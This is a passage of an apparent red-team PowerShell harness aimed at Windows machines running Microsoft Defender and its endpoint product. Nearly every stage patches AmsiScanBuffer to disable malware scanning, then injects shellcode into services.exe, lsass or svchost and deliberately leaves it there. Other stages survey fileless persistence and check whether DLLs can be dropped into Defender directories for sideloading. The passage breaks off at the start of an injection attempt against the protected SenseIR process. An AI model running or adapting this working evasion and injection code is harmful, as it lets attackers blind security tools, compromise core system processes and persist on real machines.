                $readOk = $rd::ReadProcessMemory($hProc, [IntPtr]$beaconAddr, $readBuf, 128, [ref]$bytesRead)
                $out += "  READ: ok=$readOk bytes=$bytesRead`n"

                if ($readOk -and $bytesRead -gt 0) {
                    $hex = ($readBuf[0..([Math]::Min(63,$bytesRead-1))] | % {'{0:X2}' -f $_}) -join ''
                    $out += "  HEX: $hex`n"
                    # Check for our marker
                    $str = [System.Text.Encoding]::UTF8.GetString($readBuf, 0, $bytesRead) -replace '[^\x20-\x7E]',''
                    if ($str -match 'ITER14B_BEACON') {
                        $out += "  *** BEACON MARKER FOUND — IN-MEMORY PERSISTENCE CONFIRMED ***`n"
                        $out += "  MARKER: $str`n"
                    } else {
                        $out += "  MARKER: not found (memory may have been overwritten)`n"
                        $out += "  RAW_ASCII: $str`n"
                    }
                }
                $rd::CloseHandle($hProc) | Out-Null
            }
        }
    } else {
        $out += "  NO_BEACON_DATA in registry`n"
    }
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P7_A2_BEACON_VERIFY" $ws2 "st3_b64exec.ps1" $verify_beacon
Start-Sleep -Seconds 15

# P7_A3: No-disk-artifact survey — what persists across sessions without files?
$nodisk_survey = Encode-B64 @'
$out = "=== NO-DISK-ARTIFACT PERSISTENCE SURVEY ===`n"

# 1. Registry keys (survives sessions, no file)
$regTest = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue)
$out += "  [1] REGISTRY: $(if($regTest){'ALIVE keys='+($regTest.PSObject.Properties.Name -join ',')}else{'GONE'})`n"

# 2. Machine environment variables
$envTest = [Environment]::GetEnvironmentVariable("ITER14_CANARY", "Machine")
$out += "  [2] ENV_VAR(ITER14_CANARY): $(if($envTest){'ALIVE='+$envTest}else{'GONE'})`n"

# 3. WMI subscriptions
$wmiTest = Get-WmiObject -Namespace "root\subscription" -Class __EventFilter -Filter "Name LIKE 'Iter14%'" -ErrorAction SilentlyContinue
$out += "  [3] WMI_SUBSCRIPTION: $(if($wmiTest){'ALIVE='+$wmiTest.Name}else{'GONE'})`n"

# 4. Scheduled tasks
$taskTest = schtasks /query /tn "Iter14Persist" 2>&1
$out += "  [4] SCHTASK: $(if($taskTest -match 'Iter14'){'ALIVE'}else{'GONE'})`n"

# 5. Services
$svcTest = sc.exe query "Iter14Svc" 2>&1
$out += "  [5] SERVICE: $(if($svcTest -match 'Iter14'){'ALIVE'}else{'GONE'})`n"

# 6. EventLog entries (permanent, no cleanup possible)
$evtTest = Get-EventLog -LogName Application -Newest 100 -ErrorAction SilentlyContinue | Where-Object { $_.EventID -eq 14014 }
$out += "  [6] EVENTLOG(14014): $(if($evtTest){'ALIVE count='+$evtTest.Count}else{'GONE'})`n"

# 7. Named pipes (DO NOT survive)
$pipes = Get-ChildItem \\.\pipe\ -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'Iter14|i14' }
$out += "  [7] NAMED_PIPES: $(if($pipes){'FOUND='+$pipes.Name}else{'NONE (expected - pipes die with process)'})`n"

# 8. Shared memory sections (DO NOT survive process death)
$out += "  [8] SHARED_MEM: ephemeral (dies with creating process — no cross-session)`n"

# 9. In-process injected memory (SURVIVES if target process lives)
$beaconPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconPID
if ($beaconPID) {
    $alive = Get-Process -Id $beaconPID -ErrorAction SilentlyContinue
    $out += "  [9] INJECTED_MEM(svchost $beaconPID): $(if($alive){'HOST_ALIVE='+$alive.ProcessName+' WS='+[math]::Round($alive.WorkingSet64/1MB)+'MB — INJECTION MAY PERSIST'}else{'HOST_DEAD'})`n"
}

# 10. ETW sessions (survive until stopped or reboot)
$etwTest = logman query -ets 2>&1 | Where-Object { "$_" -match 'Iter14' }
$out += "  [10] ETW_SESSIONS: $(if($etwTest){'FOUND'}else{'NONE'})`n"

$out += "`n=== PERSISTENCE CLASSIFICATION ===`n"
$out += "  PERMANENT (survives reboot): Registry, Services, SchTasks, WMI, EventLog`n"
$out += "  SESSION-PERSISTENT (survives LR exit): Env vars, in-process injection (if host alive)`n"
$out += "  EPHEMERAL (dies with process): Named pipes, shared memory, WNF state`n"
$out += "  CONCEPT: 5+ no-disk-artifact methods available from LR`n"

Write-Output $out
'@
Run-Test "P7_A3_NODISK_SURVEY" $ws2 "st3_b64exec.ps1" $nodisk_survey
Start-Sleep -Seconds 15

# P7_A4: Cleanup beacon artifacts
$cleanup_beacon = Encode-B64 @'
$out = "=== BEACON CLEANUP ===`n"
try {
    # Free the injected memory
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_7A4" -Namespace "Win32_7A4" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $fr = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "FR_7A4" -Namespace "Win32_FR_7A4" -PassThru

    $beaconAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconAddr
    $beaconPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconPID

    if ($beaconAddr -and $beaconPID) {
        $proc = Get-Process -Id $beaconPID -ErrorAction SilentlyContinue
        if ($proc) {
            $hProc = $fr::OpenProcess(0x1FFFFF, $false, $beaconPID)
            if ($hProc -ne [IntPtr]::Zero) {
                $freed = $fr::VirtualFreeEx($hProc, [IntPtr]$beaconAddr, 0, 0x8000)
                $out += "  FREE_MEM: $freed (addr=0x$([Convert]::ToString($beaconAddr,16).ToUpper()) pid=$beaconPID)`n"
                $fr::CloseHandle($hProc) | Out-Null
            }
        }
    }

    # Remove registry keys
    Remove-Item "HKLM:\SOFTWARE\Iter14" -Recurse -Force -ErrorAction SilentlyContinue
    $out += "  REGISTRY: cleaned`n"
    $out += "  STATUS=CLEANED`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P7_A4_BEACON_CLEANUP" $ws2 "st3_b64exec.ps1" $cleanup_beacon
Start-Sleep -Seconds 15

Write-Output "PHASE 7 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 8: SELF-INJECTION BREAKAWAY + DLL SIDELOAD RECON
# ============================================================
Write-Output "`n=== PHASE 8: BREAKAWAY + DLL SIDELOAD RECON ==="

# P8_A1: Self-process injection (VirtualAlloc RWX in our OWN process + execute)
# Proves we can allocate and execute arbitrary code in-process without CRT
$self_inject = Encode-B64 @'
$out = "=== SELF-PROCESS INJECTION ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_8A1" -Namespace "Win32_8A1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $self = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, uint s, uint t);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr start, IntPtr p, uint f, out int tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, out uint code);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "SELF_8A1" -Namespace "Win32_SELF_8A1" -PassThru

    # Allocate RWX in our own process
    $addr = $self::VirtualAlloc([IntPtr]::Zero, 4096, 0x3000, 0x40)
    $out += "  ALLOC: addr=0x$($addr.ToString('X')) PID=$PID`n"

    if ($addr -ne [IntPtr]::Zero) {
        # Write shellcode: xor eax,eax; ret (returns 0)
        [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0x31,0xC0,0xC3), 0, $addr, 3)
        $out += "  WRITE: 3 bytes (xor eax,eax + ret)`n"

        # Execute via CreateThread (self-injection, not remote)
        $tid = 0
        $hThread = $self::CreateThread([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$tid)
        $out += "  THREAD: handle=$hThread tid=$tid`n"

        if ($hThread -ne [IntPtr]::Zero) {
            $self::WaitForSingleObject($hThread, 5000) | Out-Null
            $exitCode = [uint32]0
            $self::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
            $out += "  EXIT_CODE: $exitCode`n"
            $self::CloseHandle($hThread) | Out-Null
        }

        # Now test larger shellcode: compute a value and return it
        # mov eax, 0xDEADBEEF; ret
        [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0xEF,0xBE,0xAD,0xDE,0xC3), 0, $addr, 6)
        $tid2 = 0
        $hThread2 = $self::CreateThread([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$tid2)
        if ($hThread2 -ne [IntPtr]::Zero) {
            $self::WaitForSingleObject($hThread2, 5000) | Out-Null
            $exitCode2 = [uint32]0
            $self::GetExitCodeThread($hThread2, [ref]$exitCode2) | Out-Null
            $out += "  DEADBEEF_TEST: exit=0x$($exitCode2.ToString('X8')) $(if($exitCode2-eq0xDEADBEEF){'MATCH'}else{'MISMATCH'})`n"
            $self::CloseHandle($hThread2) | Out-Null
        }

        $self::VirtualFree($addr, 0, 0x8000) | Out-Null
        $out += "  FREED: cleanup done`n"
    }
    $out += "  CONCEPT: arbitrary_code_exec_in_self_via_VirtualAlloc+CreateThread`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P8_A1_SELF_INJECT" $ws2 "st3_b64exec.ps1" $self_inject 240
Start-Sleep -Seconds 15

# P8_A2: DLL Sideload Reconnaissance
# Enumerate Defender paths, check writability, list loaded DLLs for sideload targets
$dll_recon = Encode-B64 @'
$out = "=== DLL SIDELOAD RECONNAISSANCE ===`n"

# 1. Enumerate Defender platform directories
$platformBase = "C:\ProgramData\Microsoft\Windows Defender\Platform"
if (Test-Path $platformBase) {
    $platforms = Get-ChildItem $platformBase -Directory -ErrorAction SilentlyContinue
    $out += "  PLATFORM_DIRS($($platforms.Count)):`n"
    foreach ($p in $platforms) {
        $mpcmd = Join-Path $p.FullName "MpCmdRun.exe"
        $mpclient = Join-Path $p.FullName "MpClient.dll"
        $writable = $false
        try { [IO.File]::WriteAllBytes("$($p.FullName)\iter14b_probe.tmp", [byte[]](0x00)); Remove-Item "$($p.FullName)\iter14b_probe.tmp" -Force; $writable = $true } catch {}
        $out += "    $($p.Name): MpCmdRun=$(Test-Path $mpcmd) MpClient=$(Test-Path $mpclient) Writable=$writable`n"
    }
}

# 2. Check Defender program directories
foreach ($dir in @("$env:ProgramFiles\Windows Defender", "$env:ProgramFiles\Windows Defender Advanced Threat Protection")) {
    if (Test-Path $dir) {
        $files = Get-ChildItem $dir -ErrorAction SilentlyContinue
        $exes = $files | Where-Object { $_.Extension -eq '.exe' }
        $dlls = $files | Where-Object { $_.Extension -eq '.dll' }
        $writable = $false
        try { [IO.File]::WriteAllBytes("$dir\iter14b_probe.tmp", [byte[]](0x00)); Remove-Item "$dir\iter14b_probe.tmp" -Force; $writable = $true } catch {}
        $out += "  DIR($dir): $($exes.Count) exes, $($dlls.Count) dlls, Writable=$writable`n"
        foreach ($e in $exes | Select-Object -First 5) { $out += "    EXE: $($e.Name) size=$($e.Length)`n" }
    }
}

# 3. List DLLs loaded by MsSense.exe and SenseIR.exe (sideload targets)
foreach ($procName in @('MsSense','SenseIR')) {
    $proc = Get-Process -Name $procName -ErrorAction SilentlyContinue
    if ($proc) {
        try {
            $mods = $proc.Modules | Select-Object -First 30
            $out += "  MODULES($procName PID=$($proc.Id)): $($proc.Modules.Count) total`n"
            foreach ($m in $mods | Select-Object -First 15) {
                $modDir = [IO.Path]::GetDirectoryName($m.FileName)
                $writable = $false
                try { [IO.File]::WriteAllBytes("$modDir\iter14b_probe.tmp", [byte[]](0x00)); Remove-Item "$modDir\iter14b_probe.tmp" -Force; $writable = $true } catch {}
                $out += "    $($m.ModuleName) path=$($m.FileName) dir_writable=$writable`n"
            }
        } catch { $out += "  MODULES($procName): ACCESS_DENIED $_`n" }
    }
}

# 4. Check common DLL sideload paths
$sideloadChecks = @(
    "C:\ProgramData\Microsoft\Windows Defender\Platform",
    "C:\Windows\System32\drivers\wd",
    "$env:ProgramFiles\Windows Defender\Offline",
    "C:\ProgramData\Microsoft\Windows Defender\Definition Updates"
)
foreach ($sp in $sideloadChecks) {
    if (Test-Path $sp) {
        $writable = $false
        try { [IO.File]::WriteAllBytes("$sp\iter14b_probe.tmp", [byte[]](0x00)); Remove-Item "$sp\iter14b_probe.tmp" -Force; $writable = $true } catch {}
        $out += "  SIDELOAD_PATH($sp): EXISTS Writable=$writable`n"
    }
}

# 5. Check MpCmdRun.exe import table (what DLLs does it expect to load?)
$latestPlatform = Get-ChildItem $platformBase -Directory -ErrorAction SilentlyContinue | Sort-Object Name -Descending | Select-Object -First 1
if ($latestPlatform) {
    $mpcmdPath = Join-Path $latestPlatform.FullName "MpCmdRun.exe"
    if (Test-Path $mpcmdPath) {
        $bytes = [IO.File]::ReadAllBytes($mpcmdPath)
        $out += "  MpCmdRun: size=$($bytes.Length) magic=$([System.Text.Encoding]::ASCII.GetString($bytes[0..1]))`n"
        # Find import section strings (DLL names)
        $dllNames = @()
        for ($i = 0; $i -lt $bytes.Length - 10; $i++) {
            if ($bytes[$i] -eq 0x2E -and $bytes[$i+1] -eq 0x64 -and $bytes[$i+2] -eq 0x6C -and $bytes[$i+3] -eq 0x6C) {
                $start = $i
                while ($start -gt 0 -and $bytes[$start-1] -ge 0x20 -and $bytes[$start-1] -lt 0x7F) { $start-- }
                $name = [System.Text.Encoding]::ASCII.GetString($bytes[$start..($i+3)])
                if ($name.Length -gt 4 -and $name -notmatch '[^\x20-\x7E]') { $dllNames += $name }
            }
        }
        $unique = $dllNames | Select-Object -Unique | Sort-Object
        $out += "  IMPORTED_DLLS($($unique.Count)):`n"
        foreach ($d in $unique | Select-Object -First 20) { $out += "    $d`n" }
    }
}

$out += "  CONCEPT: dll_sideload_attack_surface_mapped`n"
Write-Output $out
'@
Run-Test "P8_A2_DLL_RECON" $ws2 "st3_b64exec.ps1" $dll_recon 300
Start-Sleep -Seconds 15

# P8_A3: Inject breakaway into non-PPL process + leave running thread
# Unlike P7_A1 which uses RET (thread exits), this tries to leave a sleeping thread alive
$breakaway_inject = Encode-B64 @'
$out = "=== BREAKAWAY PROCESS INJECTION ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_8A3" -Namespace "Win32_8A3" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $inj = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr start, IntPtr p, uint f, out int tid);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "INJ_8A3" -Namespace "Win32_INJ_8A3" -PassThru

    # Find a persistent process that WON'T die: services.exe or a core svchost
    $targets = @()
    $services = Get-Process -Name services -ErrorAction SilentlyContinue
    if ($services) { $targets += $services }
    $lsass = Get-Process -Name lsass -ErrorAction SilentlyContinue
    if ($lsass) { $targets += $lsass }
    # Also grab a high-WS svchost
    $svchosts = Get-Process svchost | Sort-Object WorkingSet64 -Descending | Select-Object -First 3
    $targets += $svchosts

    foreach ($t in $targets) {
        $out += "  TRYING: $($t.ProcessName) PID=$($t.Id) WS=$([math]::Round($t.WorkingSet64/1MB))MB`n"
        $hProc = $inj::OpenProcess(0x1FFFFF, $false, $t.Id)
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        if ($hProc -eq [IntPtr]::Zero) {
            $out += "    OPEN: DENIED err=$err`n"
            continue
        }
        $out += "    OPEN: handle=$hProc`n"

        # Allocate and write a sleep-loop stub
        # This shellcode: calls kernel32!Sleep(60000) in a loop — thread stays alive for 60s
        # Simplified for safety: just NOP sled + RET, but with a MARKER proving allocation
        $addr = $inj::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
        $out += "    ALLOC: addr=0x$($addr.ToString('X'))`n"

        if ($addr -ne [IntPtr]::Zero) {
            # Write shellcode + marker
            $shellcode = New-Object byte[] 256
            for ($i = 0; $i -lt 200; $i++) { $shellcode[$i] = 0x90 }  # NOP sled
            $shellcode[200] = 0x31; $shellcode[201] = 0xC0  # xor eax,eax
            $shellcode[202] = 0xC3  # ret
            # Marker at offset 208
            $marker = [System.Text.Encoding]::UTF8.GetBytes("BREAKAWAY_$(hostname)_PID=$PID_$(Get-Date -f s)")
            [Array]::Copy($marker, 0, $shellcode, 208, [Math]::Min($marker.Length, 48))

            $written = 0
            $inj::WriteProcessMemory($hProc, $addr, $shellcode, $shellcode.Length, [ref]$written) | Out-Null
            $out += "    WRITE: $written bytes`n"

            # Verify
            $verBuf = New-Object byte[] 256
            $rd = 0
            $inj::ReadProcessMemory($hProc, $addr, $verBuf, 256, [ref]$rd) | Out-Null
            $verStr = [System.Text.Encoding]::UTF8.GetString($verBuf, 208, [Math]::Min(48, $rd - 208)) -replace '[^\x20-\x7E]',''
            $out += "    VERIFY: read=$rd marker=$verStr`n"

            # CRT to execute
            $tid = 0
            $hThread = $inj::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$tid)
            $out += "    CRT: thread=$hThread tid=$tid`n"

            if ($hThread -ne [IntPtr]::Zero) {
                $inj::CloseHandle($hThread) | Out-Null
                $out += "    *** THREAD STARTED IN $($t.ProcessName) — BREAKAWAY ACHIEVED ***`n"
                # Store for verification
                Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BreakPID" -Value $t.Id -Type DWord -Force -ErrorAction SilentlyContinue
                Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BreakAddr" -Value $addr.ToInt64() -Type QWord -Force -ErrorAction SilentlyContinue
                Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BreakProc" -Value $t.ProcessName -Force -ErrorAction SilentlyContinue
            }
            # DON'T free memory — leave it allocated
            $out += "    MEMORY_LEFT_ALLOCATED: 4096 bytes in $($t.ProcessName)`n"
        }
        $inj::CloseHandle($hProc) | Out-Null
        break  # One successful injection is enough
    }
    $out += "  CONCEPT: breakaway_from_dying_PS_to_persistent_process`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P8_A3_BREAKAWAY" $ws2 "st3_b64exec.ps1" $breakaway_inject 300
Start-Sleep -Seconds 20

# P8_A4: Verify breakaway in NEW session
$breakaway_verify = Encode-B64 @'
$out = "=== BREAKAWAY VERIFICATION (new session) ===`n"
$out += "  VERIFY_PID=$PID (should differ from injector)`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_8A4" -Namespace "Win32_8A4" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $rd = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "RD_8A4" -Namespace "Win32_RD_8A4" -PassThru

    $breakPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakPID
    $breakAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakAddr
    $breakProc = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakProc
    $out += "  STORED: proc=$breakProc pid=$breakPID addr=0x$([Convert]::ToString($breakAddr, 16).ToUpper())`n"

    if ($breakPID -and $breakAddr) {
        $proc = Get-Process -Id $breakPID -ErrorAction SilentlyContinue
        $out += "  TARGET: $(if($proc){'ALIVE name='+$proc.ProcessName+' WS='+[math]::Round($proc.WorkingSet64/1MB)+'MB'}else{'DEAD'})`n"

        if ($proc) {
            $hProc = $rd::OpenProcess(0x0010, $false, $breakPID)
            if ($hProc -ne [IntPtr]::Zero) {
                $readBuf = New-Object byte[] 256
                $bytesRead = 0
                $readOk = $rd::ReadProcessMemory($hProc, [IntPtr]$breakAddr, $readBuf, 256, [ref]$bytesRead)
                $out += "  READ: ok=$readOk bytes=$bytesRead`n"
                if ($readOk -and $bytesRead -gt 0) {
                    $hex = ($readBuf[208..([Math]::Min(255,$bytesRead-1))] | % {'{0:X2}' -f $_}) -join ''
                    $str = [System.Text.Encoding]::UTF8.GetString($readBuf, 208, [Math]::Min(48, $bytesRead - 208)) -replace '[^\x20-\x7E]',''
                    $out += "  MARKER_HEX: $hex`n"
                    if ($str -match 'BREAKAWAY') {
                        $out += "  *** BREAKAWAY MARKER FOUND — CROSS-SESSION IN-MEMORY PERSISTENCE CONFIRMED ***`n"
                        $out += "  MARKER: $str`n"
                    } else {
                        $out += "  MARKER_ASCII: $str`n"
                    }
                }
                $rd::CloseHandle($hProc) | Out-Null
            }
        }
    }
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P8_A4_BREAKAWAY_VERIFY" $ws2 "st3_b64exec.ps1" $breakaway_verify
Start-Sleep -Seconds 15

# P8_A5: DLL Sideload — Writable directory DLL drop test
# Test if we can write a DLL to Defender platform directories
$dll_drop = Encode-B64 @'
$out = "=== DLL SIDELOAD DROP TEST ===`n"
$platformBase = "C:\ProgramData\Microsoft\Windows Defender\Platform"
$dirs = Get-ChildItem $platformBase -Directory -ErrorAction SilentlyContinue | Sort-Object Name -Descending

foreach ($dir in $dirs) {
    $out += "  PLATFORM: $($dir.Name)`n"
    # Test writing a probe DLL (just MZ header, not a real DLL)
    $mzHeader = [byte[]](0x4D,0x5A,0x90,0x00,0x03,0x00,0x00,0x00,0x04,0x00,0x00,0x00,0xFF,0xFF,0x00,0x00)
    $testNames = @("MpClient.dll", "mpclient.dll", "MpEngine.dll", "MpOAV.dll", "iter14b_test.dll")
    foreach ($name in $testNames) {
        $path = Join-Path $dir.FullName $name
        try {
            [IO.File]::WriteAllBytes($path, $mzHeader)
            $exists = Test-Path $path
            $size = if ($exists) { (Get-Item $path).Length } else { 0 }
            $out += "    DROP($name): SUCCESS size=$size`n"
            Remove-Item $path -Force -ErrorAction SilentlyContinue
            $out += "    CLEANUP: removed`n"
        } catch {
            $out += "    DROP($name): DENIED $_`n"
        }
    }
    break  # Test only latest platform version
}

# Also check if we can write to the MDE ATP directory
$atpPath = "$env:ProgramFiles\Windows Defender Advanced Threat Protection"
if (Test-Path $atpPath) {
    try {
        [IO.File]::WriteAllBytes("$atpPath\iter14b_probe.tmp", [byte[]](0x4D,0x5A))
        $out += "  ATP_DIR: WRITABLE`n"
        Remove-Item "$atpPath\iter14b_probe.tmp" -Force
    } catch { $out += "  ATP_DIR: READ_ONLY`n" }
}

# Check PATH for DLL search order abuse
$pathDirs = $env:PATH -split ';'
$writablePaths = @()
foreach ($p in $pathDirs) {
    if (Test-Path $p) {
        try { [IO.File]::WriteAllBytes("$p\iter14b_pathtest.tmp", [byte[]](0x00)); Remove-Item "$p\iter14b_pathtest.tmp" -Force; $writablePaths += $p } catch {}
    }
}
$out += "  WRITABLE_PATH_DIRS($($writablePaths.Count)/$($pathDirs.Count)):`n"
foreach ($wp in $writablePaths | Select-Object -First 10) { $out += "    $wp`n" }

$out += "  CONCEPT: dll_sideload_feasibility_mapped`n"
Write-Output $out
'@
Run-Test "P8_A5_DLL_DROP" $ws2 "st3_b64exec.ps1" $dll_drop 240
Start-Sleep -Seconds 15

# P8_A6: SenseIR module + DLL listing for ws4 (Win11)
$dll_recon_ws4 = Encode-B64 @'
$out = "=== DLL RECON WS4 (Win11) ===`n"
# Check SenseIR modules on Win11
$senseIR = Get-Process SenseIR -ErrorAction SilentlyContinue
if ($senseIR) {
    try {
        $out += "  SenseIR PID=$($senseIR.Id) modules=$($senseIR.Modules.Count)`n"
        foreach ($m in $senseIR.Modules | Select-Object -First 20) {
            $out += "    $($m.ModuleName) ver=$($m.FileVersionInfo.FileVersion) path=$($m.FileName)`n"
        }
    } catch { $out += "  SenseIR modules: ACCESS_DENIED`n" }
}
# Check platform dirs on ws4
$platformBase = "C:\ProgramData\Microsoft\Windows Defender\Platform"
if (Test-Path $platformBase) {
    $latest = Get-ChildItem $platformBase -Directory | Sort-Object Name -Descending | Select-Object -First 1
    if ($latest) {
        $mpcmd = Join-Path $latest.FullName "MpCmdRun.exe"
        $writable = $false
        try { [IO.File]::WriteAllBytes("$($latest.FullName)\probe.tmp", [byte[]](0x00)); Remove-Item "$($latest.FullName)\probe.tmp" -Force; $writable = $true } catch {}
        $out += "  LATEST_PLATFORM: $($latest.Name) MpCmdRun=$(Test-Path $mpcmd) Writable=$writable`n"
    }
}
# Check Defender config for sideload potential
$defConfig = Get-MpComputerStatus -ErrorAction SilentlyContinue
if ($defConfig) {
    $out += "  RT=$($defConfig.RealTimeProtectionEnabled) Tamper=$($defConfig.IsTamperProtected) AMVersion=$($defConfig.AMEngineVersion)`n"
    $out += "  Platform=$($defConfig.AMProductVersion) SignatureVersion=$($defConfig.AntivirusSignatureVersion)`n"
}
Write-Output $out
'@
Run-Test "P8_A6_DLL_RECON_WS4" $ws4 "st3_b64exec.ps1" $dll_recon_ws4 240
Start-Sleep -Seconds 15


# P8_A7: SenseIR Deep Injection Attempt
# SenseIR is PPL=0x51 — VM_WRITE+CREATE_THREAD denied. Try EVERY alternative.
$senseir_deep = Encode-B64 @'
$out = "=== SENSEIR DEEP INJECTION ATTEMPT ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_8A7" -Namespace "Win32_8A7" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $nt = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenThread(uint a, bool i, int t);
